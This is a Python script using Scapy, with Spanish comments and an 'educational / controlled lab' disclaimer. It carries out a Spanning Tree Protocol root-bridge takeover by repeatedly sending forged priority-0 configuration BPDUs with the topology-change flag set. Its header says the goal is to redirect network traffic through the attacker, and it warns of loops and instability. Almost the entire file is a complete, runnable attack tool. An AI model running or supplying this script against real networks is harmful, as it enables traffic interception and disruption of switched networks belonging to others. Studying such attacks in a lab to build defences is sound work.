#!/usr/bin/env python3
"""
=============================================================
  STP Root Claim Attack Script
  Protocolo: STP - Layer 2
  Herramienta: Scapy
  Autor: Rey Marte - 2025-0684
  Uso educativo / laboratorio controlado
=============================================================

DESCRIPCIÓN:
  Envía BPDUs (Bridge Protocol Data Units) con una prioridad
  más baja que el Root Bridge actual para reclamar el rol de
  Root Bridge en la topología STP.

  Flujo del ataque:
  - Genera BPDUs con prioridad 0 (la más baja posible)
  - Los switches reciben los BPDUs y recalculan el STP
  - El atacante es elegido como nuevo Root Bridge
  - El tráfico de la red se redirija por el atacante
  - Puede causar inestabilidad y loops temporales en la red

REQUISITOS:
  - Python 3.x
  - Scapy: pip install scapy
  - Ejecutar como root

USO:
  sudo python3 stp_root.py -i <interfaz> [opciones]

EJEMPLOS:
  sudo python3 stp_root.py -i ens3
  sudo python3 stp_root.py -i ens3 -p 0 -d 1
  sudo python3 stp_root.py -i ens3 -p 0 -d 2 -v

PARÁMETROS:
  -i  Interfaz de red (ej: ens3)
  -p  Prioridad del Bridge (default: 0, mínima posible)
  -d  Delay entre BPDUs en segundos (default: 2)
  -v  Modo verbose
"""

import argparse
import sys
import time
import signal
import os
from scapy.all import (
    Ether, LLC, STP,
    sendp, get_if_hwaddr, get_if_list, conf
)


# ──────────────────────────────────────────────
#  Variables globales
# ──────────────────────────────────────────────
sent_count = 0
start_time = None


# ──────────────────────────────────────────────
#  Manejo Ctrl+C
# ──────────────────────────────────────────────
def signal_handler(sig, frame):
    elapsed = time.time() - start_time
    print(f"\n\n[!] Ataque detenido.")
    print(f"[*] BPDUs enviados      : {sent_count}")
    print(f"[*] Tiempo transcurrido : {elapsed:.2f}s")
    print(f"\n[!] ADVERTENCIA: La red puede tardar en reconverger.")
    print(f"[!] Verifica el STP con: show spanning-tree")
    sys.exit(0)


# ──────────────────────────────────────────────
#  Construir BPDU
# ──────────────────────────────────────────────
def build_bpdu(attacker_mac, priority):
    """
    Construye un BPDU Configuration con el atacante como Root Bridge.
    - root_id    : prioridad + MAC del atacante (reclamando ser root)
    - bridge_id  : prioridad + MAC del atacante (identidad del emisor)
    - root_path_cost: 0 (el atacante dice estar directamente conectado al root)
    """
    pkt = (
        Ether(dst="01:80:c2:00:00:00", src=attacker_mac) /
        LLC(dsap=0x42, ssap=0x42, ctrl=0x03) /
        STP(
            proto=0,
            version=0,
            bpdutype=0x00,          # Configuration BPDU
            bpduflags=0x01,         # Topology Change
            rootid=priority,        # Prioridad del Root Bridge
            rootmac=attacker_mac,   # MAC del atacante como Root
            pathcost=0,             # Costo 0 — directo al root
            bridgeid=priority,      # Prioridad del emisor
            bridgemac=attacker_mac, # MAC del emisor
            portid=0x8001,
            age=1,
            maxage=20,
            hellotime=2,
            fwddelay=15
        )
    )
    return pkt


# ──────────────────────────────────────────────
#  Ataque principal
# ──────────────────────────────────────────────
def stp_root_attack(iface, priority, delay, verbose):
    global sent_count, start_time

    # Validar interfaz
    if iface not in get_if_list():
        print(f"[!] Interfaz '{iface}' no encontrada.")
        print(f"[!] Interfaces disponibles: {', '.join(get_if_list())}")
        sys.exit(1)

    attacker_mac = get_if_hwaddr(iface)

    print("=" * 60)
    print("  STP Root Claim Attack - Herramienta de Laboratorio")
    print("=" * 60)
    print(f"  Interfaz     : {iface}")
    print(f"  Atacante MAC : {attacker_mac}")
    print(f"  Prioridad    : {priority} (Root Bridge actual será desplazado)")
    print(f"  Delay        : {delay}s entre BPDUs")
    print("=" * 60)
    print("[*] Iniciando ataque... Ctrl+C para detener.")
    print("[!] OBJETIVO: Reclamar el rol de Root Bridge en STP\n")

    conf.verb = 0
    start_time = time.time()
    signal.signal(signal.SIGINT, signal_handler)

    bpdu = build_bpdu(attacker_mac, priority)

    print(f"{'BPDU':<8} {'Root MAC':<20} {'Prioridad':<12} {'Estado'}")
    print("-" * 55)

    while True:
        try:
            sendp(bpdu, iface=iface, verbose=False)
            sent_count += 1

            if verbose:
                print(f"{sent_count:<8} {attacker_mac:<20} {priority:<12} [✓] Enviado")
            elif sent_count % 5 == 0 or sent_count == 1:
                elapsed = time.time() - start_time
                print(f"{sent_count:<8} {attacker_mac:<20} {priority:<12} [✓] t={elapsed:.1f}s")

        except Exception as e:
            print(f"[!] Error al enviar BPDU: {e}")
            break

        time.sleep(delay)


# ──────────────────────────────────────────────
#  Punto de entrada
# ──────────────────────────────────────────────
def main():
    parser = argparse.ArgumentParser(
        description="STP Root Claim Attack - Uso en laboratorio controlado",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Ejemplos:
  sudo python3 stp_root.py -i ens3
  sudo python3 stp_root.py -i ens3 -p 0 -d 1
  sudo python3 stp_root.py -i ens3 -p 0 -d 2 -v
        """
    )
    parser.add_argument("-i", "--iface",    required=True,      help="Interfaz de red (ej: ens3)")
    parser.add_argument("-p", "--priority", type=int, default=0, help="Prioridad del Bridge (default: 0)")
    parser.add_argument("-d", "--delay",    type=float, default=2, help="Delay entre BPDUs en segundos (default: 2)")
    parser.add_argument("-v", "--verbose",  action="store_true", help="Mostrar detalle de cada BPDU")

    args = parser.parse_args()

    if os.geteuid() != 0:
        print("[!] Este script requiere privilegios de root.")
        print("    Ejecuta: sudo python3 stp_root.py ...")
        sys.exit(1)

    stp_root_attack(args.iface, args.priority, args.delay, args.verbose)


if __name__ == "__main__":
    main()
